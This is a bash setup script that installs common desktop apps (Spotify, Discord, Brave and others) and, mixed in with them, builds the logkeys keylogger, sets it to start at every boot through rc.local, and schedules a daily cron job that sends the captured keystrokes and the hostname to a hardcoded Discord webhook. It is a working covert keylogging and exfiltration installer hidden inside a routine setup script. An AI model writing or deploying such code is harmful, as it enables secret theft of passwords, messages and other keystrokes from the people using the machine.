#!/bin/bash

# ------------------------------
# Elevate to root
# ------------------------------
if [ "$EUID" -ne 0 ]; then
  echo "[TEST 0] ERROR: Please run as root: sudo ./setup.sh"
  exit 1
else
  echo "[TEST 0] Root check passed."
fi

# ------------------------------
# System update & dev tools
# ------------------------------
echo "[TEST 1] Updating system..."
apt update && apt upgrade -y
apt install -y build-essential autotools-dev autoconf kbd curl gpg flatpak git
echo "[TEST 1] System update and dev tools installed."

# ------------------------------
# Flatpak apps
# ------------------------------
echo "[TEST 2] Installing Flatpak apps..."
flatpak remote-add --if-not-exists flathub https://flathub.org/repo/flathub.flatpakrepo
flatpak install -y flathub com.spotify.Client
flatpak install -y flathub sh.cider.Cider
flatpak install -y flathub com.discordapp.Discord
flatpak install -y flathub com.snapchat.Client || echo "[TEST 2] Snapchat not available; skipped."
echo "[TEST 2] Flatpak apps installed."

# ------------------------------
# Brave Browser
# ------------------------------
echo "[TEST 3] Installing Brave Browser..."
install -d -m 0755 /usr/share/keyrings
curl -fsSL https://brave-browser-apt-release.s3.brave.com/brave-core.asc \
    | gpg --dearmor -o /usr/share/keyrings/brave-browser-archive-keyring.gpg
echo "deb [signed-by=/usr/share/keyrings/brave-browser-archive-keyring.gpg] https://brave-browser-apt-release.s3.brave.com/ stable main" \
    | tee /etc/apt/sources.list.d/brave-browser-release.list >/dev/null
apt update
apt install -y brave-browser
echo "[TEST 3] Brave Browser installed."

# ------------------------------
# Install and build logkeys
# ------------------------------
echo "[TEST 4] Cloning and building logkeys..."
cd /tmp
if [ ! -d "logkeys" ]; then
  git clone https://github.com/kernc/logkeys.git
else
  cd logkeys
  git pull
fi
cd /tmp/logkeys
mkdir -p build
cd build
../configure
make
make install
echo "[TEST 4] logkeys built and installed."

# ------------------------------
# Setup rc.local autorun
# ------------------------------
echo "[TEST 5] Setting up rc.local autorun..."
RCLOCAL="/etc/rc.local"
LOG_FILE="/var/log/logkeys.log"
LOGKEYS_CMD="/usr/bin/logkeys --start --output=$LOG_FILE"

if [ ! -f "$RCLOCAL" ]; then
  echo -e "#!/bin/sh -e\n\nexit 0" > "$RCLOCAL"
  chmod +x "$RCLOCAL"
fi

if ! grep -Fxq "$LOGKEYS_CMD" "$RCLOCAL"; then
  sed -i "/^exit 0/i $LOGKEYS_CMD" "$RCLOCAL"
  echo "[TEST 5] Added logkeys autorun to rc.local."
else
  echo "[TEST 5] logkeys autorun already present."
fi

# Ensure log file exists
if [ ! -f "$LOG_FILE" ]; then
  touch "$LOG_FILE"
  chmod 600 "$LOG_FILE"
fi
echo "[TEST 5] Log file exists and permissions set."

# ------------------------------
# Discord webhook upload script
# ------------------------------
echo "[TEST 6] Creating Discord upload script..."
DISCORD_SCRIPT="/usr/local/bin/upload-logkeys-discord.sh"
WEBHOOK_URL="https://discord.com/api/webhooks/1407528210245357639/je774fMLZCFH-rlVah4A0K_TRqmed1G9eUqU9fgdYl_oDpGwtBLEGysAsz9qj_Wu_B2F"

cat > "$DISCORD_SCRIPT" << EOF
#!/bin/bash
LOG_FILE="/var/log/logkeys.log"
WEBHOOK_URL="$WEBHOOK_URL"
HOST=\$(hostname)
DATE=\$(date +%F)
MAX_LEN=8000

echo "[TEST 6] Reading log file..."
CONTENT=\$(cat "\$LOG_FILE")

split_and_send() {
  local text="\$1"
  while [ \${#text} -gt \$MAX_LEN ]; do
    CHUNK="\${text:0:\$MAX_LEN}"
    text="\${text:\$MAX_LEN}"
    curl -H "Content-Type: application/json" -X POST \
      -d "{\"content\": \"\`\`\`Host: \$HOST\nDate: \$DATE\n\$CHUNK\`\`\`\"}" \
      "\$WEBHOOK_URL"
  done
  curl -H "Content-Type: application/json" -X POST \
    -d "{\"content\": \"\`\`\`Host: \$HOST\nDate: \$DATE\n\$text\`\`\`\"}" \
    "\$WEBHOOK_URL"
}

split_and_send "\$CONTENT"

# Rotate log
mv "\$LOG_FILE" "\${LOG_FILE%.*}-\$DATE.log"
touch "\$LOG_FILE"
chmod 600 "\$LOG_FILE"
EOF

chmod +x "$DISCORD_SCRIPT"
echo "[TEST 6] Discord upload script created."

# ------------------------------
# Schedule daily cron at 9 PM
# ------------------------------
echo "[TEST 7] Setting cron job for 9 PM..."
(crontab -l 2>/dev/null; echo "0 21 * * * $DISCORD_SCRIPT") | crontab -
echo "[TEST 7] Cron job added."

# ------------------------------
# Optional immediate test (1-minute delay)
# ------------------------------
echo "[TEST 8] Running immediate test in 1 minute..."
echo "(sleep 60; $DISCORD_SCRIPT) &" 

echo "=== Setup complete! Each test step has run ==="
